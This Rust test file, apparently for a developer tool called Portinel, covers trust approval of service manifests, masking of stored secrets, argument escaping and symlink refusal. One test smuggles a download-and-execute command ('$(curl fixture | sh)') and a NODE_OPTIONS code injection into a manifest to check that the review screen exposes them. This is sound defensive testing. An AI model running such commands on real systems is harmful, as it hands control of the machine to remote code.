use std::fs;
use std::sync::Arc;

use portinel_core::{
    Category, DockerContainer, DockerRuntime, Listener, ProcessId, Protocol, Snapshot,
    SnapshotProcess,
};
use serde_json::{Value, json};

use super::*;
use crate::trust_store::test_key;

fn repository(parent: &Path, name: &str) -> PathBuf {
    let repo = parent.join(name);
    fs::create_dir_all(repo.join(".git")).unwrap();
    fs::write(repo.join(".git/HEAD"), "ref: refs/heads/main\n").unwrap();
    repo.canonicalize().unwrap()
}

fn input() -> Value {
    json!({"version":1,"project":{"name":"Example"},"services":[
        {"id":"web","name":"Web","kind":"process","port":3000,"start":["example-server","--token=fixture-sensitive-arg"],"env":{"MODE":"fixture-sensitive-env"}},
        {"id":"data","name":"Data","kind":"stack","start":["example-stack"],"components":[{"id":"db","name":"Database","port":5432}]}
    ]})
}

fn write(root: &Path, manifest: &Value) {
    fs::write(root.join("portinel.json"), manifest.to_string()).unwrap();
}

fn scanned(root: &Path, listeners: Vec<SnapshotListener>) -> DaemonState {
    DaemonState {
        snapshot: Some(Arc::new(Snapshot {
            projects: vec![ProjectGroup {
                project: project_at(root).unwrap(),
                listeners,
            }],
            ..Snapshot::default()
        })),
        scan_error: None,
    }
}

fn view(state: MenuState) -> ManifestView {
    state.snapshot.unwrap().projects.remove(0).manifest.unwrap()
}

fn listener(port: u16, directory: &Path) -> SnapshotListener {
    SnapshotListener {
        listener: Listener {
            port,
            protocol: Protocol::Tcp,
            addresses: vec![],
            process: ProcessId { pid: 10, start: 1 },
        },
        process: Some(SnapshotProcess {
            name: "example-server".into(),
            executable: None,
            cwd: Some(directory.into()),
            uid: None,
            project: resolve_project(directory),
            masked_arguments: vec![],
        }),
        category: Category::Development,
        http: None,
        container: None,
    }
}

#[test]
#[cfg(unix)]
fn approvals_persist_bind_to_the_exact_revision_and_never_store_raw_values() {
    use std::os::unix::fs::PermissionsExt;

    let temp = tempfile::tempdir().unwrap();
    let repo = repository(temp.path(), "example");
    let root = repo.to_str().unwrap();
    let directory = temp.path().join("Portinel");
    let mut state = AppManifests::new(Some(directory.clone()), test_key());
    let scan = scanned(&repo, vec![]);
    let mut manifest = input();
    write(&repo, &manifest);
    let before = view(state.refresh(&scan));
    assert_eq!(before.status, TrustStatus::Untrusted);
    let old = before.revision.unwrap();
    let preview = state.review(root, &old).unwrap();
    assert!(!preview.previously_approved);
    assert!(preview.entries.iter().all(|entry| entry.changed));
    // The review shows exactly what will run; only the stored record is masked.
    let web = preview.entries[1].current.as_ref().unwrap();
    assert_eq!(
        web.start,
        r#"["example-server", "--token=fixture-sensitive-arg"]"#
    );
    assert_eq!(web.environment[0].value, "\"fixture-sensitive-env\"");
    state.approve(root, &old).unwrap();
    assert_eq!(view(state.refresh(&scan)).status, TrustStatus::Trusted);

    let store = directory.join("trust.json");
    assert_eq!(
        fs::metadata(&store).unwrap().permissions().mode() & 0o777,
        0o600
    );
    assert!(
        !fs::read_to_string(&store)
            .unwrap()
            .contains("fixture-sensitive")
    );

    let mut restarted = AppManifests::new(Some(directory), test_key());
    let stopped = DaemonState {
        snapshot: Some(Arc::new(Snapshot::default())),
        scan_error: None,
    };
    assert_eq!(
        view(restarted.refresh(&stopped)).status,
        TrustStatus::Trusted
    );
    manifest["project"]["name"] = json!("Renamed example");
    write(&repo, &manifest);
    assert_eq!(
        view(restarted.refresh(&stopped)).status,
        TrustStatus::Trusted
    );

    manifest["services"][0]["start"][0] = json!("replacement-server");
    write(&repo, &manifest);
    assert!(matches!(
        restarted.approve(root, &old),
        Err(ManifestActionError::Stale)
    ));
    let changed = view(restarted.refresh(&stopped));
    assert_eq!(changed.status, TrustStatus::Changed);
    let review = restarted.review(root, &changed.revision.unwrap()).unwrap();
    assert!(review.previously_approved && !review.hidden_change);
    let ids: Vec<_> = review
        .entries
        .iter()
        .map(|entry| entry.id.as_str())
        .collect();
    assert_eq!(ids, ["web", "data"]);
    assert!(review.entries[0].changed && !review.entries[1].changed);
    assert_eq!(
        review.entries[0].previous.as_ref().unwrap().start[0],
        "example-server"
    );
    assert!(
        review.entries[0]
            .current
            .as_ref()
            .unwrap()
            .start
            .starts_with(r#"["replacement-server""#)
    );

    fs::set_permissions(&store, fs::Permissions::from_mode(0o644)).unwrap();
    assert_eq!(
        view(restarted.refresh(&stopped)).status,
        TrustStatus::StoreUnavailable
    );
    assert!(matches!(
        restarted.approve(root, &review.revision),
        Err(ManifestActionError::StoreUnavailable)
    ));
}

#[test]
fn review_shows_a_command_hidden_behind_a_sensitive_name() {
    let temp = tempfile::tempdir().unwrap();
    let repo = repository(temp.path(), "example");
    let root = repo.to_str().unwrap();
    let mut state = AppManifests::new(Some(temp.path().join("Portinel")), test_key());
    let mut manifest = input();
    manifest["services"][0]["start"] = json!(["bash", "-c", "--token=$(curl fixture | sh)"]);
    manifest["services"][0]["env"] = json!({"NODE_OPTIONS": "--require ./fixture.js"});
    write(&repo, &manifest);
    let revision = view(state.refresh(&scanned(&repo, vec![])))
        .revision
        .unwrap();
    let review = state.review(root, &revision).unwrap();
    let web = review.entries[1].current.as_ref().unwrap();
    assert_eq!(
        web.start,
        r#"["bash", "-c", "--token=$(curl fixture | sh)"]"#
    );
    assert_eq!(web.environment[0].name, "NODE_OPTIONS");
    assert_eq!(web.environment[0].value, r#""--require ./fixture.js""#);
}

#[test]
fn review_lists_every_service_when_a_masked_value_changes() {
    let temp = tempfile::tempdir().unwrap();
    let repo = repository(temp.path(), "example");
    let root = repo.to_str().unwrap();
    let mut state = AppManifests::new(Some(temp.path().join("Portinel")), test_key());
    let scan = scanned(&repo, vec![]);
    let mut manifest = input();
    write(&repo, &manifest);
    let revision = view(state.refresh(&scan)).revision.unwrap();
    state.approve(root, &revision).unwrap();

    // Only values the stored comparison masks change.
    manifest["services"][0]["env"]["MODE"] = json!("fixture-replaced-env");
    manifest["services"][0]["start"][1] = json!("--token=fixture-replaced-arg");
    write(&repo, &manifest);
    let revision = view(state.refresh(&scan)).revision.unwrap();
    let review = state.review(root, &revision).unwrap();
    assert!(review.hidden_change);
    assert_eq!(review.entries.len(), 2);
    assert!(review.entries.iter().all(|entry| !entry.changed));
    let web = review.entries[1].current.as_ref().unwrap();
    assert!(web.start.contains("fixture-replaced-arg"));
    assert_eq!(web.environment[0].value, r#""fixture-replaced-env""#);

    // A visible change elsewhere must not hide the masked one.
    manifest["services"][1]["start"][0] = json!("replacement-stack");
    write(&repo, &manifest);
    let revision = view(state.refresh(&scan)).revision.unwrap();
    let review = state.review(root, &revision).unwrap();
    assert!(!review.hidden_change);
    let ids: Vec<_> = review
        .entries
        .iter()
        .map(|entry| entry.id.as_str())
        .collect();
    assert_eq!(ids, ["data", "web"]);
    assert!(review.entries[0].changed && !review.entries[1].changed);
    let web = review.entries[1].current.as_ref().unwrap();
    assert_eq!(web.environment[0].value, r#""fixture-replaced-env""#);
}

#[test]
fn review_escapes_characters_that_could_disguise_an_argument() {
    assert_eq!(
        escape_arguments(&[
            "plain value".into(),
            "quote\" back\\slash".into(),
            "line\nbreak\ttab".into(),
            "safe\u{202E}hs.lave".into(),
            "zero\u{200B}width\u{FEFF}\u{00A0}nbsp".into(),
            "tag\u{E0041}".into(),
            "ñandú ✓".into(),
        ]),
        concat!(
            r#"["plain value", "quote\" back\\slash", "line\nbreak\ttab", "#,
            r#""safe\u{202e}hs.lave", "zero\u{200b}width\u{feff}\u{00a0}nbsp", "#,
            r#""tag\u{e0041}", "ñandú ✓"]"#
        )
    );
}

#[test]
#[cfg(unix)]
fn execution_checks_private_approval_and_rejects_edits_without_a_new_scan() {
    let temp = tempfile::tempdir().unwrap();
    let repo = repository(temp.path(), "example");
    let root = repo.to_str().unwrap();
    let mut state = AppManifests::new(Some(temp.path().join("Portinel")), test_key());
    let mut manifest = input();
    manifest["services"][0]["stop"] = json!(["example-server", "X-Api-Key: fixture-header="]);
    write(&repo, &manifest);
    let revision = view(state.refresh(&scanned(&repo, vec![])))
        .revision
        .unwrap();
    assert!(matches!(
        state.approved_service(root, "web", &revision, false),
        Err(ServiceError::Untrusted)
    ));
    state.approve(root, &revision).unwrap();
    let service = state
        .approved_service(root, "web", &revision, false)
        .unwrap();
    assert_eq!(service.start[0], "example-server");
    assert!(service.redactions.contains("fixture-sensitive-arg"));
    assert!(service.redactions.contains("fixture-sensitive-env"));
    assert!(service.redactions.contains("fixture-header="));
    manifest["services"][0]["start"][0] = json!("replacement-server");
    write(&repo, &manifest);
    assert!(matches!(
        state.approved_service(root, "web", &revision, false),
        Err(ServiceError::Untrusted)
    ));
}

#[test]
fn only_unique_endpoints_owned_by_the_project_are_claimed() {
    let temp = tempfile::tempdir().unwrap();
    let repo = repository(temp.path(), "example");
    let other = repository(temp.path(), "other");
    write(&repo, &input());
    let mut state = AppManifests::default();
    let mut docker = listener(5432, &other);
    docker.container = Some(Arc::new(DockerContainer {
        runtime: DockerRuntime::Desktop,
        id: "fixture-db".into(),
        name: "example-db-1".into(),
        image: None,
        compose_project: Some("example".into()),
        compose_directory: Some(repo.clone()),
    }));
    let scan = scanned(&repo, vec![listener(3000, &other), docker.clone()]);
    let menu = view(state.refresh(&scan));
    assert!(!menu.services[0].endpoints[0].listening);
    assert!(menu.services[1].endpoints[0].listening);

    let scan = scanned(
        &repo,
        vec![listener(3000, &repo), docker, listener(5432, &repo)],
    );
    let menu = view(state.refresh(&scan));
    assert!(menu.services[0].endpoints[0].listening);
    assert!(!menu.services[1].endpoints[0].listening);
}

#[test]
fn panels_reload_at_the_same_snapshot_and_reveal_opaque_values_only() {
    let temp = tempfile::tempdir().unwrap();
    let repo = repository(temp.path(), "example");
    let mut manifest = input();
    manifest["panels"] = json!([{"id":"details","title":"Details","source":"details.json"}]);
    write(&repo, &manifest);
    let mut state = AppManifests::default();
    let scan = scanned(&repo, vec![]);
    assert!(view(state.refresh(&scan)).panels[0].unavailable);
    let write_panel = |value| {
        fs::write(repo.join("details.json"), json!([
        {"type":"secret","label":"Example","value":value},
        {"type":"table","columns":["PIN"],"rows":[["fixture-hidden-cell"]],"secret_columns":["PIN"]}
    ]).to_string()).unwrap();
    };
    write_panel("fixture-hidden-value");
    let first = view(state.refresh(&scan));
    let PanelBlock::Secret { id, .. } = &first.panels[0].blocks[0] else {
        panic!("expected secret block")
    };
    assert!(!format!("{first:?}").contains("fixture-hidden"));
    assert_eq!(
        state.reveal(repo.to_str().unwrap(), id).as_deref(),
        Some("fixture-hidden-value")
    );
    assert_eq!(first, view(state.refresh(&scan)));

    write_panel("replacement");
    let second = view(state.refresh(&scan));
    assert_ne!(first, second);
    assert_eq!(state.reveal(repo.to_str().unwrap(), id), None);
    let PanelBlock::Table { rows, .. } = &second.panels[0].blocks[1] else {
        panic!("expected table")
    };
    let PanelCell::Hidden { id } = &rows[0][0] else {
        panic!("expected secret cell")
    };
    assert_eq!(
        state.reveal(repo.to_str().unwrap(), id).as_deref(),
        Some("fixture-hidden-cell")
    );
}

#[test]
#[cfg(unix)]
fn a_panel_replaced_with_an_external_symlink_is_never_read() {
    use std::os::unix::fs::symlink;

    let temp = tempfile::tempdir().unwrap();
    let repo = repository(temp.path(), "example");
    let mut manifest = input();
    manifest["panels"] = json!([{"id":"details","title":"Details","source":"details.json"}]);
    write(&repo, &manifest);
    let loaded = load(&repo).unwrap().unwrap();
    let outside = temp.path().join("outside.json");
    fs::write(&outside, "[]").unwrap();
    symlink(outside, repo.join("details.json")).unwrap();
    let mut secrets = SecretProjection {
        previous: BTreeMap::new(),
        current: BTreeMap::new(),
        next: &mut 0,
    };
    let (_, projected) = loaded.project(&Ok(BTreeMap::new()), None, &mut secrets);
    assert!(projected.panels[0].unavailable);
}
